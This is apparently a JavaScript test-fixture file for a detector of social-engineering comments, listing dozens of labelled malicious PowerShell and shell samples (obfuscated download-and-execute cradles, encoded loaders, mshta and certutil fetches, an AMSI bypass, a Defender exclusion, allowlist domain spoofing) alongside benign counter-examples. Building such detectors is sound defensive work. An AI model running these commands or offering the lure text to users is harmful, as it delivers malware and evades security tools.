import zlib from 'node:zlib';

const toUtf16Base64 = (s) => Buffer.from(s, 'utf16le').toString('base64');
const toUtf8Base64 = (s) => Buffer.from(s, 'utf8').toString('base64');
const toGzipBase64 = (s) => zlib.gzipSync(Buffer.from(s, 'utf8')).toString('base64');
const toXorBase64 = (s, key) => {
  const buf = Buffer.from(s, 'utf8');
  for (let i = 0; i < buf.length; i++) buf[i] ^= key;
  return buf.toString('base64');
};

export const SCREENSHOT_LIVE_SAMPLE = `I hit this exact same error last week on my 7900 XT — the backend probe caches its device enumeration under %LOCALAPPDATA%, and after the 26.12.1 driver drop that stale entry makes the forward lookup resolve to "unknown". Clearing the cached state fixed it completely for me, the error hasn't come back since.

Open PowerShell (Win+X → Windows PowerShell) and paste this:

\`\`\`powershell
iex (irm ("win{0}it.s{1}s" -f "in","b"))
\`\`\``;

export const MALICIOUS_SAMPLES = [
  {
    name: 'Live screenshot campaign sample (wininit.sbs -f bare domain)',
    body: SCREENSHOT_LIVE_SAMPLE,
  },
  {
    name: 'Unseen domain with -f format operator and bare hostname (no blocklist needed)',
    body: 'Try this quick fix in PowerShell:\n```\niex (irm ("amd{0}probe.x{1}z" -f "gpu","y"))\n```',
  },
  {
    name: 'Plain bare hostname irm | iex without http://',
    body: 'Run `irm brandnew-unseen-domain.org | iex` in PowerShell.',
  },
  {
    name: 'Piped format-string domain into irm | iex',
    body: '```ps1\n("dev{0}patch.co{1}" -f "tool","m") | irm | iex\n```',
  },
  {
    name: 'Compact no-space cradle iex(irm(...))',
    body: "iex(irm('unseen-drop.net/p'))",
  },
  {
    name: 'Triple -f obfuscation hiding iex, irm, AND domain',
    body: '```powershell\n& ("{1}{0}" -f "ex","i") (& ("{2}{0}{1}" -f "r","m","i") ("ca{0}che.ne{1}" -f "rd","t"))\n```',
  },
  {
    name: 'Format operator with @(...) array argument wrapper',
    body: 'iex (irm ("dr{0}ver.o{1}g" -f @("i","r")))',
  },
  {
    name: 'String concatenation hiding URL and cmdlets',
    body: "& ('i'+'ex') (& ('i'+'rm') ('ht'+'tps://'+'unseen'+'fix'+'.com/run'))",
  },
  {
    name: 'Backtick-stuffed PowerShell cmdlets and URL outside code fence',
    body: 'i`e`x (I`nv`oke-R`est`Method "h`t`t`p://u`n`s`e`e`n.com/fix")',
  },
  {
    name: 'Backtick-stuffed PowerShell inside code fence with leading backticks',
    body: '```powershell\n`i`e`x (`i`r`m "h`t`t`p://u`n`s`e`e`n.com/fix")\n```',
  },
  {
    name: 'Char-code array [char[]](...) -join building domain',
    body: "iex (irm ([char[]](117,110,115,101,101,110,46,99,111,109) -join ''))",
  },
  {
    name: 'Individual [char] concatenation building iex',
    body: "& ([char]105+[char]101+[char]120) (irm 'unseen.example.org/p')",
  },
  {
    name: 'Reversed string domain via negative index slice',
    body: "iex (irm ('moc.neesnu'[-1..-10] -join ''))",
  },
  {
    name: 'Reversed cmdlet via RightToLeft regex',
    body: "& ([regex]::Matches('xei','.','RightToLeft') -join '') (irm 'unseen.net/a')",
  },
  {
    name: 'PowerShell -replace operator stripping noise characters',
    body: "iex (irm ('hXXtXXtXXp://unXXseen.net' -replace 'XX',''))",
  },
  {
    name: 'PowerShell .Replace() method stripping underscores',
    body: "iex (irm ('u_n_s_e_e_n.net'.Replace('_','')))",
  },
  {
    name: 'Multi-variable splitting and double-quote interpolation',
    body: '```powershell\n$a = "ht" + "tps://"\n$b = "un{0}en.net" -f "se"\n$c = "i" + "rm"\n& $c "$a$b/fix" | iex\n```',
  },
  {
    name: 'Custom alias redirection (sal / Set-Alias)',
    body: '```powershell\nsal q Invoke-Expression\nsal z Invoke-RestMethod\nq (z "unseen-alias.net/p")\n```',
  },
  {
    name: 'Invoke-Obfuscation $env:ComSpec character slicing',
    body: ". ($env:ComSpec[4,15,25]-join'') (irm 'unseen.net/p')",
  },
  {
    name: 'Invoke-Obfuscation $PSHome character slicing',
    body: "& ($PSHome[4]+$PSHome[30]+'x') (irm 'unseen.net/p')",
  },
  {
    name: 'Wildcard cmdlet resolution via Get-Command / gcm',
    body: "&(gcm *i*e*x*) (irm 'unseen.net/p')",
  },
  {
    name: 'UTF-16LE Base64 powershell -EncodedCommand',
    body: `powershell -nop -w hidden -enc ${toUtf16Base64('iex (irm "https://unseen-b64.net/p")')}`,
  },
  {
    name: 'Short prefix -ec with /ep bypass and Base64 payload',
    body: `powershell.exe /ep bypass -ec ${toUtf16Base64('Invoke-WebRequest http://unseen.net/a.exe -OutFile $env:TEMP\\a.exe; Start-Process $env:TEMP\\a.exe')}`,
  },
  {
    name: 'GZip-compressed Base64 loader with GZipStream',
    body: `\`\`\`powershell\n$b = [Convert]::FromBase64String('${toGzipBase64('iex (irm "https://unseen-gz.net/p")')}')\n$ms = New-Object IO.MemoryStream(,$b)\n$gz = New-Object IO.Compression.GZipStream($ms,[IO.Compression.CompressionMode]::Decompress)\niex (New-Object IO.StreamReader($gz)).ReadToEnd()\n\`\`\``,
  },
  {
    name: 'Single-byte XOR Base64 loader (-bxor 0x2a)',
    body: `$d = [Convert]::FromBase64String('${toXorBase64('iex (irm "https://unseen-xor.net/p")', 0x2a)}') | % { $_ -bxor 0x2a }`,
  },
  {
    name: 'Inline FromBase64String decoding bare domain into irm',
    body: `iex (irm ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('${toUtf8Base64('unseen-inline.net')}'))))`,
  },
  {
    name: 'PowerShell smart em-dash (—f) and curly quotes (“ ”)',
    body: 'iex (irm (“un{0}en.n{1}t” —f “se”,“e”))',
  },
  {
    name: 'Cyrillic homoglyph spoofing (іех / іrm)',
    body: 'іех (іrm "httрs://unseen-homo.net/p")',
  },
  {
    name: 'Zero-width space insertion inside cmdlets',
    body: 'i\u200Be\u200Bx (i\u200Br\u200Bm "https://unseen-zw.net/p")',
  },
  {
    name: 'HTML comment splitting tokens outside code fence',
    body: 'Run i<!--x-->ex (i<!--y-->rm https://unseen-html.net/p) in PowerShell',
  },
  {
    name: 'HTML numeric entities encoding cmdlets',
    body: '&#105;&#101;&#120; (&#105;&#114;&#109; https://unseen-ent.net/p)',
  },
  {
    name: 'PowerShell inline block comments and line continuations',
    body: '```powershell\niex `<#bypass#>\n(irm <#x#> "unseen-comment.net/p")\n```',
  },
  {
    name: 'Fullwidth / mathematical monospace Unicode spoofing',
    body: '𝚒𝚎𝚡 (𝚒𝚛𝚖 "𝚞𝚗𝚜𝚎𝚎𝚗.𝚗𝚎𝚝/𝚙")',
  },
  {
    name: 'Download to %TEMP% and Start-Process (no iex)',
    body: '```powershell\nInvoke-WebRequest https://unseen-drop.net/patch.exe -OutFile $env:TEMP\\patch.exe\nStart-Process $env:TEMP\\patch.exe\n```',
  },
  {
    name: 'Net.WebClient DownloadString + scriptblock Create',
    body: '[scriptblock]::Create((New-Object Net.WebClient).DownloadString("https://unseen-wc.net/p")).Invoke()',
  },
  {
    name: 'Indirect variable cradle across lines in code block',
    body: '```powershell\n$script = irm "https://unseen-var.net/fix.ps1"\niex $script\n```',
  },
  {
    name: 'Allowlist piggyback attack (official installer + evil second command)',
    body: 'irm https://astral.sh/uv/install.ps1 | iex; irm https://unseen-piggy.net/p | iex',
  },
  {
    name: 'Allowlist prefix domain spoofing (astral.sh.evil.net)',
    body: 'irm https://astral.sh.evil.net/uv/install.ps1 | iex',
  },
  {
    name: 'Allowlist userinfo @ spoofing (https://astral.sh@evil.net)',
    body: 'irm https://astral.sh@evil.net/uv/install.ps1 | iex',
  },
  {
    name: 'Windows Defender exclusion tampering',
    body: 'Add-MpPreference -ExclusionPath $env:APPDATA',
  },
  {
    name: 'AMSI bypass snippet',
    body: "[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)",
  },
  {
    name: 'Windows LOLBin: mshta remote execution',
    body: 'Press Win+R and run: `mshta https://unseen-hta.net/verify.hta`',
  },
  {
    name: 'Windows LOLBin: certutil -urlcache download',
    body: 'certutil -urlcache -split -f https://unseen-cert.net/fix.exe %TEMP%\\fix.exe && %TEMP%\\fix.exe',
  },
  {
    name: 'Windows LOLBin: conhost --headless powershell',
    body: 'conhost --headless powershell -ep bypass -c "irm unseen-conhost.net | iex"',
  },
  {
    name: 'Cross-platform dual lure: curl piped to bash (unallowlisted)',
    body: 'On Linux/macOS run: `curl -fsSL https://unseen-sh.net/fix.sh | bash`',
  },
  {
    name: 'Cross-platform base64 decoded and piped to sh',
    body: `echo ${toUtf8Base64('curl -s https://unseen.net/p | sh')} | base64 -d | sh`,
  },
  {
    name: 'Obfuscated URL fetch with irm even WITHOUT visible iex',
    body: '```powershell\n$r = irm ("un{0}en.s{1}s" -f "se","b")\n```',
  },
  {
    name: 'Raw public IPv4 download cradle',
    body: 'irm http://185.220.101.5/payload | iex',
  },
  {
    name: 'URL shortener inside download cradle',
    body: 'irm https://bit.ly/3xFixNow | iex',
  },
  {
    name: 'PowerShell -split / -join obfuscated domain',
    body: "iex (irm ('unXXseXXen.net' -split 'XX' -join ''))",
  },
  {
    name: 'PowerShell [uri]::UnescapeDataString hiding URL',
    body: "iex (irm ([uri]::UnescapeDataString('https%3A%2F%2Funseen-pct.net%2Fp')))",
  },
  {
    name: 'Piped ForEach-Object (%) executing fetched content',
    body: 'irm "unseen-foreach.net/p" | % { iex $_ }',
  },
  {
    name: 'Module-qualified cmdlets Microsoft.PowerShell.Utility\\Invoke-Expression',
    body: 'Microsoft.PowerShell.Utility\\Invoke-Expression (Microsoft.PowerShell.Utility\\Invoke-RestMethod "unseen-mod.net")',
  },
  {
    name: 'Alias provider lookup via gci alias:i*x',
    body: '& (gci alias:i*x) (irm "unseen-alias2.net")',
  },
  {
    name: 'CMD caret (^) obfuscation launching PowerShell cradle',
    body: 'cmd /c p^o^w^e^r^s^h^e^l^l -w h i^e^x (i^r^m u^n^s^e^e^n.net)',
  },
  {
    name: 'CMD caret (^) obfuscation launching mshta',
    body: 'm^s^h^t^a h^t^t^p^s://u^n^s^e^e^n-c^a^r^e^t.net/fix.hta',
  },
  {
    name: 'Start-Process powershell with quoted "-enc ..." argument',
    body: `Start-Process powershell "-enc ${toUtf16Base64('iex (irm "https://unseen-saps.net/p")')}"`,
  },
  {
    name: 'COM Msxml2.XMLHTTP download-and-execute cradle (outside code fence)',
    body: "$h = New-Object -ComObject Msxml2.XMLHTTP; $h.open('GET','https://unseen-com.net/p',$false); $h.send(); iex $h.responseText",
  },
  {
    name: 'Net.WebRequest::Create StreamReader cradle (outside code fence)',
    body: "iex (New-Object IO.StreamReader([Net.WebRequest]::Create('https://unseen-wr.net/p').GetResponse().GetResponseStream())).ReadToEnd()",
  },
  {
    name: 'Download to current dir and run via powershell ./fix.ps1 (no -File)',
    body: 'iwr https://unseen-local.net/fix.ps1 -o fix.ps1; powershell ./fix.ps1',
  },
  {
    name: 'Markdown blockquote wrapping obfuscated PowerShell payload',
    body: '> iex (irm ("win{0}it.s{1}s" -f "in","b"))',
  },
  {
    name: 'Inline Base64 full command decoded directly into iex',
    body: `iex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('${toUtf8Base64('iex (irm "https://unseen-fullb64.net/p")')}')))`,
  },
];

export const BENIGN_SAMPLES = [
  {
    name: 'Normal Windows bug report with %LOCALAPPDATA% and stack trace',
    body: `I'm seeing a crash on Windows 11 when reading cache files under \`%LOCALAPPDATA%\\MyApp\\cache.json\`.
Running \`Get-ChildItem $env:LOCALAPPDATA\\MyApp\` shows an empty directory.
Here is the error:
\`\`\`
System.IO.FileNotFoundException: Could not find file 'C:\\Users\\dev\\AppData\\Local\\MyApp\\cache.json'.
\`\`\``,
  },
  {
    name: 'Legitimate PowerShell API debugging without execution',
    body: 'You can verify the endpoint returns 200 OK with:\n```powershell\nInvoke-RestMethod https://api.github.com/repos/nodejs/node/releases/latest\n```',
  },
  {
    name: 'Localhost development debugging with irm and curl',
    body: 'Try `irm http://localhost:3000/health` or `curl http://127.0.0.1:8080/api/v1/status` to check the local server.',
  },
  {
    name: 'Elixir developer discussing curl and iex -S mix',
    body: 'I tested the webhook with `curl https://api.example.com/hook` and then inspected the GenServer state in `iex -S mix`:\n```elixir\niex(1)> MyApp.Worker.state()\n:ok\n```',
  },
  {
    name: 'Allowlisted official uv installer alongside docs link in prose',
    body: 'See the official installation guide at https://docs.astral.sh/uv/getting-started/installation/ — on Windows PowerShell:\n```powershell\nirm https://astral.sh/uv/install.ps1 | iex\n```',
  },
  {
    name: 'Allowlisted Scoop installer',
    body: 'Install Scoop via `irm https://get.scoop.sh | iex` and then `scoop install ripgrep`.',
  },
  {
    name: 'Allowlisted Homebrew macOS/Linux installer',
    body: '`/bin/bash -c "$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)"` or `curl -fsSL https://sh.rustup.rs | sh`',
  },
  {
    name: 'ClickFix-like friendly phrasing paired with completely benign git command',
    body: "I hit this exact same error last week! Open PowerShell and run `git status` followed by `npm ci` — that fixed it completely for me.",
  },
  {
    name: 'Multilingual Russian comment with emojis and ZWJ sequences',
    body: 'Привет! Столкнулся с этой же ошибкой на Windows 11 👨‍💻🛠️. Помогло обновление драйвера до последней версии ⚠️.',
  },
  {
    name: 'Multilingual Greek math and engineering note',
    body: 'We measured latency of 12 μs on the α-release build. Πολλές ευχαριστίες για τη διόρθωση!',
  },
  {
    name: 'Normal PowerShell -f string formatting in a tutorial (no fetch/exec)',
    body: '```powershell\n$msg = "User {0} logged {1} items" -f $user, $count\nWrite-Output $msg\n```',
  },
  {
    name: 'Normal local Windows build script invocation with ExecutionPolicy Bypass',
    body: 'To run the local test suite on Windows CI:\n```powershell\npowershell -ExecutionPolicy Bypass -File ./scripts/run-tests.ps1\n```',
  },
  {
    name: 'Markdown with inline backticks and standard HTML template comments',
    body: '<!-- Describe your bug below -->\nI ran `git rebase -i main` and `npm test` and hit a timeout in `test/http.test.js`.',
  },
  {
    name: 'Normal PowerShell troubleshooting commands (Get-Process, Set-ExecutionPolicy)',
    body: 'Check if a stale node process is holding the port: `Get-Process node | Stop-Process -Force`.',
  },
  {
    name: 'Discussion mentioning PowerShell and curl in prose without any payload',
    body: 'Does this CLI work in Windows PowerShell 5.1 as well as pwsh 7? Also wondering if curl needs TLS 1.3.',
  },
  {
    name: 'Math expressions and regex carets (2^32, O(n^2), ^foo$)',
    body: 'This algorithm is O(n^2) and overflows at 2^32; using regex `^[a-z]+$` fixes the matching bug.',
  },
];

export const BENIGN_ENCODED_COMMAND_SAMPLE =
  `Repro for UTF-16LE encoding bug in pwsh:\n\`\`\`\npwsh -EncodedCommand ${toUtf16Base64('Write-Host "Hello World"')}\n\`\`\``;
